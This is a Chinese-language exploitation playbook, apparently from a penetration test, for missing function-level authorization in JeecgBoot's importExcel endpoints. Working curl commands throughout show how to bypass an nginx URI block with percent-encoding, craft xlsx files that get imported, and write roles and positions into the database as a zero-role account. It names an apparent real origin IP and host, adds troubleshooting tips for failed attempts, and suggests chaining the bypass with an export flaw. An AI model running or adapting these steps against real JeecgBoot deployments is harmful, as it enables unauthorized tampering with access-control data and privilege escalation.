# JeecgBoot 3.9.x /sys/{role,position,category,checkRule}/importExcel 功能级鉴权缺失（BFLA）

判型要点：**「已登录即可」≠「有权限」**。JeecgBoot 用 Shiro JwtFilter 统一挡未登录（401/93B「token为空!」），
但各叶子的功能级权限由注解/权限码控制；这几个 importExcel 叶子没有权限校验，零角色账号即可调用并真落库。
边缘 nginx 若按 URI 字面匹配 `importExcel|exportXls` 直接 403，只是**边缘拦截**，用单字符百分号编码即可绕过，
不要据此判定「导入链不可打」（旧负面结论已被本条推翻）。

## 前置条件

1. JeecgBoot 3.x / Pro（3.9.3 实测），上下文前缀 `/jeecgboot`（从 `/_app.config.js` 的 `VITE_GLOB_API_URL` 取，
   猜 `/jeecg-boot` 会命中 SPA 兜底）。
2. **任一已登录账号**即可，不需要任何权限码/角色/部门。本次用 admin 建的「零角色零部门」账号：
   - admin 会话 `POST /jeecgboot/sys/user/add` 建号；
   - 新账号 `POST /jeecgboot/sys/mLogin` 取 `X-Access-Token`（口令按 `/sys/getEncryptedString` 的 AES key/iv 加密后提交）。
3. 客户端必须能保留原始百分号编码：**`curl --path-as-is`**（或 python `http.client`）。
   python `requests` / urllib3 会把 `%69` 归一化回 `i`，从而又撞回 nginx 403 —— 这是最常见的「复现不了」原因。
4. 直连源站 IP 并置 `Host` 头（本次 121.43.52.210 + `Host: admin.dkfvtg.cn`），绕开 CDN 干扰。
5. 串行 ≥3s，避免风控把结论污染成 5xx。

## 第 0 步：基线（三态，缺一不可）

```bash
C=(--noproxy '*' --path-as-is -sk --max-time 25)
H='https://<HOST>'; P='/jeecgboot'

# a) 原始路径 —— 期望被边缘拦（nginx 默认页）
curl "${C[@]}" -o /dev/null -w '[raw] %{http_code} %{size_download}\n' -X POST "$H$P/sys/role/importExcel"
#   → 403 / 564B nginx/1.28.3 默认页

# b) 单字符编码 —— 期望到达应用层（无 token 时是应用自己的 401 JSON）
curl "${C[@]}" -X POST "$H$P/sys/role/%69mportExcel"
#   → 200 / 93B {"success":false,"message":"token为空!","code":401}
#   命中这个 JSON 就说明「已过 nginx、到 Shiro」，编码绕过成功

# c) 对照叶子（有鉴权的）
curl "${C[@]}" -X POST "$H$P/sys/dict/%69mportExcel" -H "X-Access-Token: $LOW" -F 'file=@dummy.xlsx'
#   → 510「没有权限，请联系管理员分配权限！」  ← 有鉴权
#   user 叶子同理 510
```

判据：
- `%69` 后回 **401「token为空!」** = 绕过成功（应用层在说话）；
- `%69` 后仍 **403/564B nginx** = 边缘规则做了归一化，换双写编码（`%2569`）或换分隔符再试；
- 带低权 token 回 **510** = 该叶子有鉴权，收手；
- 带低权 token 回 **200 + 「共0行数据全部导入成功！」/「文件导入成功！数据行数：0」** = 无鉴权，进入第 2 步。

四个无鉴权叶子实测：`role` / `position` / `category` / `checkRule`。

## 第 1 步：造一个「能被 AutoPoi 解析出数据行」的 xlsx（关键坑）

手搓的「标题行只写 A 列、无合并、无样式」的 xlsx 会被 AutoPoi 解析成 **0 行**，
回执仍是「共0行数据全部导入成功！」——极易被误读为「接口通了但没落库」。正确做法：

1. 用 admin 会话先把导出件拉下来当模板：
   ```bash
   curl "${C[@]}" "$H$P/sys/role/%65xportXls" -H "X-Access-Token: $ADMIN" -o z_role.xls
   ```
   （`%65`=e，绕过同一个 `exportXls` 403 规则。）
2. 用 openpyxl 打开导出件，**只改数据行**（保留 titleRows=2 的跨列标题行、mergeCells、共享样式），
   表头行文本必须是实体 `@Excel` 名称（role: `角色名称/角色编码/描述`；position: `职务名称/职务编码`）。
3. 另存为 `role_imp.xlsx` / `position_imp.xlsx`，值全部换成可检索的唯一串
   （本次 `qa24844role` / `qa24844rcode` / `qa24844desc`、`qa24844pcode` / `qa24844pname`）。

## 第 2 步：以零角色账号真实落库

```bash
LOW='<零角色账号的 X-Access-Token>'

# role
curl "${C[@]}" -X POST "$H$P/sys/role/%69mportExcel" \
  -H "X-Access-Token: $LOW" -F 'file=@role_imp.xlsx'
# → 200 / 146B {"code":200,"message":"共1行数据全部导入成功！","success":true}

# position（第二个实体，排除单点特例）
curl "${C[@]}" -X POST "$H$P/sys/position/%69mportExcel" \
  -H "X-Access-Token: $LOW" -F 'file=@position_imp.xlsx'
# → 200 / 146B {"code":200,"message":"共1行数据全部导入成功！"}
```

## 第 3 步：回读佐证（写入真的发生了，且审计指向低权账号）

```bash
curl "${C[@]}" "$H$P/sys/role/list?roleCode=qa24844rcode&pageNo=1&pageSize=10" \
  -H "X-Access-Token: $ANY"
# → {"code":0,"result":{"total":1,"records":[{"id":"2123513054289297410",
#      "createBy":"qa24844low","roleCode":"qa24844rcode","roleName":"qa24844role",
#      "description":"qa24844desc","tenantId":0}]}}

curl "${C[@]}" "$H$P/sys/position/list?code=qa24844pcode" -H "X-Access-Token: $ANY"
# → total=1，id=2123512896927399937，createBy=qa24844low
```

`createBy` = 低权账号是决定性证据：数据不是 admin 预置的。

## 第 4 步：清理（必做）

```bash
curl "${C[@]}" -X DELETE "$H$P/sys/role/delete?id=2123513054289297410"     -H "X-Access-Token: $ADMIN"  # 删除角色成功
curl "${C[@]}" -X DELETE "$H$P/sys/position/delete?id=2123512896927399937" -H "X-Access-Token: $ADMIN"  # 删除成功!
curl "${C[@]}"        "$H$P/sys/role/list?roleCode=qa24844rcode" -H "X-Access-Token: $ADMIN"  # total=0
curl "${C[@]}"        "$H$P/sys/position/list?code=qa24844pcode" -H "X-Access-Token: $ADMIN"  # total=0
# 测试账号 qa24844low 一并删除
```

## 影响与延伸

- 直接后果：**配置/授权数据篡改**（可造角色、造职务、造分类与校验规则），为后续提权铺路。
- 与 CVE-2025-1097x 族（export 弱授权，越低权账号批量导出用户数据）**同源**：同一批叶子缺方法级校验，
  只是方向不同——export 是读、importExcel 是写。
- 同一 `%XX` 单字符编码绕过手法对已证实的「角色/职务导出访问控制验证」同样适用，可一把梭读+写。
- 边界：**匿名不可用**（不带 token 仍是 401「token为空!」），必须持有一枚有效会话；这不是无凭据漏洞。

## 常见失败原因速查

| 现象 | 原因 |
|---|---|
| 一直 403/564B nginx | 用了 requests/urllib3，`%69` 被归一化；换 `curl --path-as-is` 或 http.client |
| 200 但回「共0行数据全部导入成功！」 | xlsx 结构不对（无 titleRows=2 跨列标题/mergeCells/样式），或表头不是实体的 @Excel 名称 |
| 510「没有权限，请联系管理员分配权限！」 | 该叶子有鉴权（如 dict、user），不是本条的目标面 |
| 401「token为空!」 | 确认编码已绕过，只是没带 `X-Access-Token` |
| 落库了但 list 查不到 | 查的是别的租户/别的唯一键；导入时 tenantId 默认 0 |